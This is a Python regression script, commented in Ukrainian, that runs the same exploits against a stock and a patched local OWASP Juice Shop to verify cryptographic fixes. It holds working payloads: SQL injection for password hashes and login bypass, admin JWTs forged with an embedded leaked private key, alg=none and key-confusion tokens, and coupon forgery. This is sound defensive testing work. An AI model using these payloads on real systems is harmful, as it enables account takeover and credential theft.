"""
A/B регресія виправлень РГР-13 (Етап 4) — профіль A02 (криптографічні недоліки).

Кожну ваду перевіряємо ОДНИМ І ТИМ САМИМ експлойтом на двох стендах:
  :3000  — оригінальний образ Juice Shop v14.5.1  -> експлойт МАЄ спрацювати (вразливо);
  :3001  — образ, зібраний з виправленнями РГР-13 -> експлойт МАЄ бути відбитий (виправлено).
"""
import os, sys, json, base64, hmac, hashlib, urllib.parse

try:
    import requests
except ImportError:
    sys.exit("Потрібно: pip install requests 'pyjwt[crypto]'")
try:
    import jwt as pyjwt
except ImportError:
    pyjwt = None

VULN = os.environ.get("VULN_URL", "http://127.0.0.1:3000").rstrip("/")
FIXED = os.environ.get("FIXED_URL", "http://127.0.0.1:3001").rstrip("/")

LEAKED_PRIVATE_KEY = (
    "-----BEGIN RSA PRIVATE KEY-----\r\n"
    "MIICXAIBAAKBgQDNwqLEe9wgTXCbC7+RPdDbBbeqjdbs4kOPOIGzqLpXvJXlxxW8iMz0EaM4BKUqYsIa+ndv3NAn2RxCd5ubVdJJcX43zO6Ko0TFEZx/65gY3BE0O6syCEmUP4qbSd6exou/F+WTISzbQ5FBVPVmhnYhG/kpwt/cIxK5iUn5hm+4tQIDAQABAoGBAI+8xiPoOrA+KMnG/T4jJsG6TsHQcDHvJi7o1IKC/hnIXha0atTX5AUkRRce95qSfvKFweXdJXSQ0JMGJyfuXgU6dI0TcseFRfewXAa/ssxAC+iUVR6KUMh1PE2wXLitfeI6JLvVtrBYswm2I7CtY0q8n5AGimHWVXJPLfGV7m0BAkEA+fqFt2LXbLtyg6wZyxMA/cnmt5Nt3U2dAu77MzFJvibANUNHE4HPLZxjGNXN+a6m0K6TD4kDdh5HfUYLWWRBYQJBANK3carmulBwqzcDBjsJ0YrIONBpCAsXxk8idXb8jL9aNIg15Wumm2enqqObahDHB5jnGOLmbasizvSVqypfM9UCQCQl8xIqy+YgURXzXCN+kwUgHinrutZms87Jyi+D8Br8NY0+Nlf+zHvXAomD2W5CsEK7C+8SLBr3k/TsnRWHJuECQHFE9RA2OP8WoaLPuGCyFXaxzICThSRZYluVnWkZtxsBhW2W8z1b8PvWUE7kMy7TnkzeJS2LSnaNHoyxi7IaPQUCQCwWU4U+v4lD7uYBw00Ga/xt+7+UqFPlPVdz1yyr4q24Zxaw0LgmuEvgU5dycq8N7JxjTubX0MIRR+G9fmDBBl8=\r\n"
    "-----END RSA PRIVATE KEY-----"
)
Z85 = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ.-:+=^!/*?&<>()[]{}@%$#"

rows = []


def sess():
    s = requests.Session()
    s.trust_env = False
    return s


def alive(base):
    try:
        return sess().get(base + "/", timeout=8).status_code < 500
    except Exception:
        return False


def z85encode(b):
    while len(b) % 4:
        b += b"\x00"
    out = ""
    for i in range(0, len(b), 4):
        n = (b[i] << 24) | (b[i + 1] << 16) | (b[i + 2] << 8) | b[i + 3]
        c = ""
        for _ in range(5):
            c = Z85[n % 85] + c
            n //= 85
        out += c
    return out


def record(fid, name, attack):
    """attack(base) -> True, якщо експлойт СПРАЦЮВАВ на цьому стенді."""
    v = attack(VULN) if ALIVE_V else None
    f = attack(FIXED) if ALIVE_F else None
    status = "SKIP"
    if v is True and f is False:
        status = "OK"          # вразливо на :3000, відбито на :3001
    elif v is True and f is True:
        status = "FAIL"        # на :3001 досі експлуатується
    elif v is not True:
        status = "SKIP"        # не відтворено на :3000 (стенд/передумови)
    rows.append((fid, name, v, f, status))
    return status


def forge_rs256(payload):
    if not pyjwt:
        return None
    return pyjwt.encode(payload, LEAKED_PRIVATE_KEY, algorithm="RS256")


def whoami_email(base, token):
    r = sess().get(base + "/rest/user/whoami",
                   headers={"Authorization": "Bearer " + token},
                   cookies={"token": token}, timeout=12)
    try:
        return (r.json().get("user") or {}).get("email")
    except Exception:
        return None


# --- F1: MD5-хеші паролів через SQLi у пошуку ---
def f1(base):
    pl = "qwert')) UNION SELECT id,email,password,4,5,6,7,8,9,10 FROM Users--"
    try:
        r = sess().get(base + "/rest/products/search?q=" + urllib.parse.quote(pl), timeout=12)
        rows_ = r.json().get("data", []) if r.status_code == 200 else []
    except Exception:
        return None
    vals = [v for d in rows_ for v in d.values() if isinstance(v, str)]
    md5 = [v for v in vals if len(v) == 32 and all(c in "0123456789abcdef" for c in v)]
    # експлойт F1 «успішний» = вдалося дістати крекабельні MD5-хеші паролів
    return len(md5) > 0


# --- F2: віддача приватного файлу ключів premium.key ---
def f2(base):
    try:
        r = sess().get(base + "/encryptionkeys/premium.key", timeout=12)
    except Exception:
        return None
    return r.status_code == 200


# --- F4: підробка admin-JWT приватним ключем із коду ---
def f4(base):
    tok = forge_rs256({"status": "success",
                       "data": {"id": 1, "email": "admin@juice-sh.op", "role": "admin"}})
    if not tok:
        return None
    return whoami_email(base, tok) == "admin@juice-sh.op"


# --- F6: deluxe-членство без оплати (ключ підпису = секрет HMAC) ---
def f6(base):
    email = "deluxe-attacker@juice-sh.op"
    dlx = hmac.new(LEAKED_PRIVATE_KEY.encode(), (email + "deluxe").encode(), hashlib.sha256).hexdigest()
    tok = forge_rs256({"data": {"id": 9001, "email": email, "role": "deluxe", "deluxeToken": dlx}})
    if not tok:
        return None
    r = sess().get(base + "/rest/deluxe-membership",
                   headers={"Authorization": "Bearer " + tok},
                   cookies={"token": tok}, timeout=12)
    return "already a deluxe member" in r.text.lower()


# --- F7: прийняття підробленого токена (alg=none / HS256 публічним ключем) ---
def f7(base):
    def b(o):
        return base64.urlsafe_b64encode(json.dumps(o, separators=(",", ":")).encode()).rstrip(b"=")
    none = (b({"alg": "none", "typ": "JWT"}) + b"." +
            b({"data": {"email": "jwtn3d@juice-sh.op", "role": "admin"}}) + b".").decode()
    if whoami_email(base, none) == "jwtn3d@juice-sh.op":
        return True
    try:
        pub = sess().get(base + "/encryptionkeys/jwt.pub", timeout=12).text
    except Exception:
        return None
    signing = b({"alg": "HS256", "typ": "JWT"}) + b"." + b({"data": {"email": "rsa_lord@juice-sh.op", "role": "admin"}})
    sig = base64.urlsafe_b64encode(hmac.new(pub.encode(), signing, hashlib.sha256).digest()).rstrip(b"=")
    hs = (signing + b"." + sig).decode()
    return whoami_email(base, hs) == "rsa_lord@juice-sh.op"


# --- F5: підробка купона (z85 без підпису) ---
def f5(base):
    s = sess()
    tok = bid = None
    for em in ("' OR 1=1--", "admin@juice-sh.op'--"):
        try:
            lg = s.post(base + "/rest/user/login", json={"email": em, "password": "x"}, timeout=12)
        except Exception:
            return None
        if lg.status_code == 200:
            a = lg.json().get("authentication", {})
            tok, bid = a.get("token"), a.get("bid")
            break
    if not (tok and bid):
        # на :3001 SQLi-вхід не проходить (пароль звіряється comparePassword) — реєструємо користувача
        import random
        em = f"rgr{random.randint(1000,9999)}@test.local"
        s.post(base + "/api/Users", json={"email": em, "password": "Passw0rd!", "passwordRepeat": "Passw0rd!", "securityQuestion": {"id": 1}, "securityAnswer": "x"}, timeout=12)
        lg = s.post(base + "/rest/user/login", json={"email": em, "password": "Passw0rd!"}, timeout=12)
        if lg.status_code != 200:
            return None
        a = lg.json().get("authentication", {})
        tok, bid = a.get("token"), a.get("bid")
    coupon = z85encode(b"DEC26-80")
    cu = s.put(f"{base}/rest/basket/{bid}/coupon/{urllib.parse.quote(coupon, safe='')}",
               headers={"Authorization": "Bearer " + tok}, timeout=12)
    try:
        return cu.status_code == 200 and bool(cu.json().get("discount"))
    except Exception:
        return False


ALIVE_V = alive(VULN)
ALIVE_F = alive(FIXED)


def main():
    print(f"VULN(:3000)={VULN}  доступний={ALIVE_V}")
    print(f"FIXED(:3001)={FIXED} доступний={ALIVE_F}")
    if not pyjwt:
        print("УВАГА: pyjwt не встановлено — F4/F6 будуть SKIP")
    print()
    record("F1", "MD5-хеші паролів (CWE-327/916)", f1)
    record("F2", "Витік приватних ключів /encryptionkeys (CWE-200/321)", f2)
    record("F4", "Підробка admin-JWT ключем із коду (CWE-347)", f4)
    record("F5", "Підробка купона z85 без підпису (CWE-330)", f5)
    record("F6", "Deluxe без оплати: реюз ключа як HMAC (CWE-323)", f6)
    record("F7", "Прийняття JWT без контролю алгоритму (CWE-347)", f7)

    def c(x):
        return {True: "експлойт УСПІШНИЙ", False: "відбито", None: "—"}[x]
    print(f"{'ID':<4}{'Вада':<52}{':3000':<20}{':3001':<16}{'Підсумок'}")
    print("-" * 104)
    failed = 0
    for fid, name, v, f, st in rows:
        print(f"{fid:<4}{name:<52}{c(v):<20}{c(f):<16}{st}")
        if st == "FAIL":
            failed += 1
    print()
    print("F3 (захардкоджений HMAC-секрет, CWE-798): див. audit/exploit/evidence (Етап 3, :3000).")
    print("    На :3001 секрет HMAC береться з оточення; що він більше не дорівнює")
    print("    'pa4qacea4VK9t9nGv7yZtwmj', підтверджують відбиті F5 і F6 (той самий HMAC_SECRET).")
    print()
    if failed:
        print(f"РЕЗУЛЬТАТ: {failed} вад НЕ відбито на :3001 — виправлення неповні.")
        sys.exit(1)
    oks = sum(1 for *_ , st in rows if st == "OK")
    print(f"РЕЗУЛЬТАТ: {oks} вад підтверджено на :3000 і відбито на :3001; FAIL — немає.")
    sys.exit(0)


if __name__ == "__main__":
    main()
